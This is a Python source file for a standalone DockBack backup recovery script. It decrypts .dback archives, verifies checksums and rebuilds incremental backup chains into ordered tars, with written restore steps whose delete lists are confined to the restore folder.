NOTHING_TO_EXTRACT_STEP = "     # no file changed since the generation before: there is nothing to extract"
ORDER_FILE = "APPLY_ORDER.txt"
STAGING_MARK = ".part-"
# A delete list holds one path after another, each ended by a NUL byte, so that
# a name with a line break in it stays one path. DockBack's own restore hands
# its list to xargs the same way.
DELETE_LIST_SUFFIX = ".removed.list"
PATH_END = "\0"
READ_LIST_STEP = "     # to read the list first: tr '\\0' '\\n' < %s"
REMOVE_STEP = "     (cd RESTORE_DIR && xargs -0 rm -rf -- < ../%s)"
LEFT_OUT_STEP = ("     # left out of that list: %d path(s) that are absolute, climb out of RESTORE_DIR "
                 "or hold a NUL byte. No backup writes such a path.")
ID_SHOWN = 12
UNNAMED_GENERATION = "gen"
NAME_SAFE = re.compile(r"[A-Za-z0-9_-]+")
CLIMBS_OUT = ".."


def _short_id(manifest):
    """The start of a generation's id, for the file names the tool writes and
    the shell lines of the order: only characters that mean nothing to a shell
    or in a path."""
    short = str(manifest.get("backup_id") or "")[:ID_SHOWN]
    if not NAME_SAFE.fullmatch(short):
        return UNNAMED_GENERATION
    return short


def _stays_inside(path):
    """Whether a path of a delete list is relative and stays inside the folder
    it is removed from, which is what DockBack's own restore asks of one
    (sanitizeVolPaths in internal/backup/volindex.go)."""
    if not isinstance(path, str) or not path.strip():
        return False
    if path.startswith("/") or PATH_END in path:
        return False
    return CLIMBS_OUT not in path.split("/")


def _delete_list(manifest):
    """The paths a delta removes before it is laid over the generation before
    it, and how many of the manifest's were left out."""
    listed = (manifest.get("replaced") or []) + (manifest.get("deleted") or [])
    kept = [path for path in listed if _stays_inside(path)]
    return kept, len(listed) - len(kept)


def _removal_steps(out_dir, list_name, manifest):
    """The APPLY_ORDER lines that remove what one delta saw deleted or replaced,
    after writing the list they read. No lines when the delta removes nothing."""
    kept, left_out = _delete_list(manifest)
    steps = []
    if kept:
        with open(os.path.join(out_dir, list_name), "wb") as listed:
            listed.write("".join(path + PATH_END for path in kept).encode("utf-8", "surrogateescape"))
        steps.append("     # first remove %d path(s) listed in %s:" % (len(kept), list_name))
        steps.append(READ_LIST_STEP % list_name)
        steps.append(REMOVE_STEP % list_name)
    if left_out:
        print("warning: %d path(s) of %s's delete list were left out: they are absolute, climb out "
              "of the folder being restored or hold a NUL byte" % (left_out, _short_id(manifest)),
              file=sys.stderr)
        steps.append(LEFT_OUT_STEP % left_out)
    return steps


def _member_size(tar_path, member):
    """Size in bytes of one member of a plain tar. None when it holds no such
    member, or when this reader cannot take the tar: the size only words a line
    of the order, and must never be what stops a recovery."""
    try:
        with tarfile.open(tar_path) as archive:
            for entry in archive:
                if entry.name == member:
                    return entry.size
    except (tarfile.TarError, OSError):
        return None
    return None


def _extract_step(out_tar, tar_name, manifest):
    """The APPLY_ORDER line that lays one generation's files over RESTORE_DIR.
    A delta taken when no file had changed holds a zero-byte volumes-delta.tar,
    which tar refuses as "not a tar archive", so its line says there is nothing
    to extract instead of asking for a step that fails."""
    if not manifest.get("incremental"):
        return EXTRACT_STEP % (tar_name, FULL_MEMBER)
    if _member_size(out_tar, DELTA_MEMBER) == 0:
        return NOTHING_TO_EXTRACT_STEP
    return EXTRACT_STEP % (tar_name, DELTA_MEMBER)


def apply_chain(args, master, private_key=None):
    """Resolve an incremental backup's parent chain from a directory of .dback files
    and emit ordered plain tars plus an APPLY_ORDER.txt describing how to rebuild the
    volume state (F61): extract the full baseline, then for each delta remove the paths
    it deleted or replaced and extract it OVER the result. Fails closed if any link is missing, if its recorded
    parent checksum doesn't match (the same cryptographic pin the app enforces), or if a manifest of the folder
    is not one DockBack wrote under this key."""
    chain_dir = args.apply_chain
    if not os.path.isdir(chain_dir):
        die("--apply-chain must be a directory containing the chain's .dback files: %s" % chain_dir)

    # Index every .dback in the directory by its backup id, with its manifest.
    by_id = {}       # backup_id -> {"dback":path, "man":manifest}
    for name in sorted(os.listdir(chain_dir)):
        if not name.endswith(".dback"):
            continue
        p = os.path.join(chain_dir, name)
        beside = chain_manifests_beside(p)
        if not beside:
            continue
        man = load_chain_manifest(beside, master)
        bid = man.get("backup_id")
        if bid:
            by_id[bid] = {"dback": p, "man": man}

    # Start from the target archive's manifest and walk parents to the full baseline.
    if args.manifest and not os.path.exists(args.manifest):
        die("manifest not found: %s" % args.manifest)
    target_manifests = [args.manifest] if args.manifest else chain_manifests_beside(args.infile)
    if not target_manifests:
        die("cannot find the manifest for --in; pass --manifest")
    target_man = load_chain_manifest(target_manifests, master)
    chain = []
    seen = set()
    cur = target_man.get("backup_id")
    # Make sure the target itself is indexed (it may live outside chain_dir).
    if cur and cur not in by_id:
        by_id[cur] = {"dback": args.infile, "man": target_man}
    while cur:
        if cur in seen:
            die("backup chain has a cycle at %s" % cur)
        seen.add(cur)
        node = by_id.get(cur)
        if not node:
            die("backup chain is broken: %s is missing from %s" % (cur, chain_dir))
        chain.append(node)
        man = node["man"]
        parent = man.get("parent")
        if not parent:
            break
        pnode = by_id.get(parent)
        if not pnode:
            die("backup chain is broken: parent %s of %s is missing from %s" % (parent, cur, chain_dir))
        pin = man.get("parent_cipher_sha256")
        actual = pnode["man"].get("cipher_sha256")
        if pin and actual and pin != actual:
            die("backup chain integrity check failed: parent %s does not match the pin in %s" % (parent, cur))
        cur = parent
    chain.reverse()  # oldest (full) -> newest
    if not chain or chain[0]["man"].get("incremental"):
        die("backup chain has no full baseline")
    out_dir = args.out or (args.infile + ".chain")
    _refuse_used_output(out_dir)
    if args.verify:
        verify_chain(chain)

    # Everything is written to a folder of its own beside the output and moved
    # into place in one step, so the output is either the whole chain or absent.
    staging = "%s%s%d" % (os.path.abspath(out_dir), STAGING_MARK, os.getpid())
    os.makedirs(os.path.dirname(staging), exist_ok=True)
    os.mkdir(staging)
    try:
        _write_chain(chain, staging, master, private_key)
        if os.path.isdir(out_dir):
            os.rmdir(out_dir)
        os.rename(staging, out_dir)
    except BaseException as failure:
        shutil.rmtree(staging, ignore_errors=True)
        if isinstance(failure, (OSError, subprocess.CalledProcessError)):
            die("could not write the chain: %s\n  Nothing was left in %s." % (failure, out_dir))
        raise
    print("\nRecovered %d generation(s) into: %s" % (len(chain), out_dir))
    print("Follow: %s" % os.path.join(out_dir, ORDER_FILE))


def _refuse_used_output(out_dir):
    """Stop before anything is read or written when the output folder is in use:
    writing into a folder that holds an earlier result could leave a mix of the
    two if this run failed partway."""
    if not os.path.lexists(out_dir):
        return
    if not os.path.isdir(out_dir):
        die("--out for --apply-chain is a folder, and this is not one: %s" % out_dir)
    if os.listdir(out_dir):
        die("the output folder already holds files: %s\n"
            "  A chain is written to a new or empty folder, so that an earlier result is\n"
            "  never mixed with a later one. Nothing was changed. Name another folder with\n"
            "  --out, or move this one away and run this again." % out_dir)


def _write_chain(chain, out_dir, master, private_key):
    """Write every generation's tar, its delete list and the order into out_dir."""
    order_lines = [
        "DockBack incremental restore — from this folder, mkdir RESTORE_DIR and run these IN THIS ORDER.",
        "Run as root, so that owners come back too.",
        "Each delta first removes the paths it lists, then is extracted OVER the previous state.",
        "",
    ]
    for i, node in enumerate(chain):
        man = node["man"]
        kind = "full baseline" if not man.get("incremental") else "delta"
        generation = "%02d_%s" % (i, _short_id(man))
        tar_name = generation + ".tar"
        out_tar = os.path.join(out_dir, tar_name)
        print("Decrypting %s (%s)…" % (_short_id(man), kind))
        _decrypt_one_to_tar(node["dback"], man, master, out_tar, private_key)
        order_lines.append("%d) %s  [%s]" % (i + 1, tar_name, kind))
        order_lines.extend(_removal_steps(out_dir, generation + DELETE_LIST_SUFFIX, man))
        order_lines.append(_extract_step(out_tar, tar_name, man))
        order_lines.append("")
    with open(os.path.join(out_dir, ORDER_FILE), "w") as of:
        of.write("\n".join(order_lines))


def main():
    ap = argparse.ArgumentParser(
        description="Recover a DockBack (.dback) backup without DockBack.",
        epilog="Example: dockback-recover.py --key @key.txt --in b.dback --verify --out b.tar")
    ap.add_argument("--key", metavar="HEX|@FILE",
                    help="64-hex master key, or @path to a file containing it. "
                         "Required for normal backups; a write-only backup with a "
                         "plaintext manifest needs only --private-key")
    ap.add_argument("--private-key", dest="private_key", metavar="B64|@FILE",
                    help="offline X25519 private key (base64, or @path) for a "
                         "WRITE-ONLY backup — the only thing that can decrypt it")
    ap.add_argument("--in", dest="infile", required=True, metavar="FILE",
                    help="the .dback archive to recover")
    ap.add_argument("--out", metavar="FILE",
                    help="output tar path (default: <input>.tar)")
    ap.add_argument("--manifest", metavar="FILE",
                    help="the .manifest.json sidecar (auto-detected next to --in if omitted)")
    ap.add_argument("--verify", action="store_true",
                    help="check the archive's SHA-256 against the manifest before decrypting; "
                         "with --apply-chain, every generation of the chain before any is written")
    ap.add_argument("--apply-chain", metavar="DIR",
                    help="for an incremental backup: resolve the parent chain from the "
                         ".dback files in DIR and emit ordered tars + APPLY_ORDER.txt "
                         "(--out is the output directory). DIR must also hold what DockBack "
                         "wrote beside each archive: its manifest, and for a readable "
                         "manifest the .sig file that signs it")
    args = ap.parse_args()

    if not os.path.exists(args.infile):
        die("input archive not found: %s" % args.infile)

    key = load_key(args.key) if args.key else None
    priv = load_private_key(args.private_key) if args.private_key else None

    # Incremental chain reconstruction (F61) — emit ordered tars for the whole chain.
    if args.apply_chain:
        if key is None:
            die("--apply-chain needs --key (chain manifests and parents are read "
                "with the master key)")
        apply_chain(args, key, priv)
        return

    # An app-backup (DockBack's own DB) is a distinct artifact with its own header.
    if is_app_backup(args.infile):
        if args.verify:
            print("note: --verify applies to container backups (which carry a "
                  "manifest checksum); an app-backup is integrity-checked by its "
                  "GCM tags instead.", file=sys.stderr)
        if key is None:
            die("an app-backup is sealed with the master key — pass --key")
        recover_app_backup(args, key)
        return

    manifest_path = args.manifest or find_manifest(args.infile)
    if manifest_path and manifest_path.endswith(".enc") and key is None:
        die("this backup's manifest sidecar is sealed with the master key — pass "
            "--key as well as --private-key")
    manifest = load_manifest(manifest_path, key) if manifest_path else None
    if manifest is None:
        # Said before decrypting, because the failure that follows is an
        # authentication error that reads as a wrong key or a damaged file.
        print("note: no manifest was found beside this archive (%s%s or %s%s), and none "
              "was given with --manifest.\n"
              "  A backup made by a current DockBack keeps its own key in that manifest and "
              "cannot be opened without it:\n"
              "  copy the manifest from the same folder of the destination and run this again.\n"
              "  Carrying on as for a backup from before per-backup keys existed, which needs none."
              % (os.path.basename(args.infile), MANIFEST_SUFFIX,
                 os.path.basename(args.infile), SEALED_MANIFEST_SUFFIX), file=sys.stderr)
    if args.manifest and not os.path.exists(args.manifest):
        die("manifest not found: %s" % args.manifest)

    if not _HAVE_CRYPTOGRAPHY:
        print("note: using the pure-Python AES-GCM fallback (no 'cryptography' package). "
              "This is correct but slow for large archives — install 'cryptography' "
              "(pip install cryptography) to speed it up.", file=sys.stderr)

    # --verify: the manifest's cipher_sha256 is over the WHOLE input file.
    if args.verify:
        if not manifest:
            die("--verify needs the manifest (pass --manifest or place the "
                "'<archive>.manifest.json' sidecar next to the archive)")
        print("Verifying archive checksum (SHA-256 of the ciphertext)…")
        print("  OK: %s" % verified_checksum(args.infile, manifest))

    arch_key, enveloped = resolve_archive_key(key, manifest, priv)
    print_summary(manifest, enveloped)

    out_path = args.out or (args.infile + ".tar" if not args.infile.endswith(".dback")
                            else args.infile[:-len(".dback")] + ".tar")
    algo = ((manifest or {}).get("format", {}) or {}).get("algorithm", "") if manifest else ""

    # Decrypt to a temp compressed file, then decompress to a temp output, then
    # atomically move into place — so a failure never leaves partial/garbage output.
    tmp_compressed = out_path + ".compressed.part"
    tmp_out = out_path + ".part"
    try:
        print("Decrypting archive…")
        decrypt_archive(args.infile, arch_key, tmp_compressed)
        # Choose the decompressor from the decrypted stream's own magic (robust, and
        # it recognises an already-plain tar — e.g. a legacy app-backup — as "none").
        sniffed = sniff_compression(tmp_compressed)
        if sniffed is None:
            os.replace(tmp_compressed, out_path)
            if os.path.exists(tmp_out):
                os.remove(tmp_out)
            print("\nRecovered: %s" % out_path)
            print("List contents:  tar -tf %s" % shell_word(out_path))
            print("Extract all:    tar -xf %s" % shell_word(out_path))
            return
        algo = sniffed
        print("Decompressing (%s)…" % algo)
        if decompress(algo, tmp_compressed, tmp_out):
            os.replace(tmp_out, out_path)
            os.remove(tmp_compressed)
            print("\nRecovered: %s" % out_path)
            print("List contents:  tar -tf %s" % shell_word(out_path))
            print("Extract all:    tar -xf %s" % shell_word(out_path))
        else:
            # No zstd available — keep the compressed tar and tell the user the
            # one command that finishes the job.
            compressed_path = out_path + ".zst"
            os.replace(tmp_compressed, compressed_path)
            if os.path.exists(tmp_out):
                os.remove(tmp_out)
            print("\nDecrypted, but this machine has no zstd to decompress it.")
            print("Recovered (compressed): %s" % compressed_path)
            print("Finish with either:")
            print("  zstd -d %s -o %s" % (shell_word(compressed_path), shell_word(out_path)))
            print("  tar --zstd -xf %s" % shell_word(compressed_path))
    except SystemExit:
        for p in (tmp_compressed, tmp_out):
            if os.path.exists(p):
                os.remove(p)
        raise
    except BaseException:
        for p in (tmp_compressed, tmp_out):
            if os.path.exists(p):
                os.remove(p)
        raise


if __name__ == "__main__":
    main()
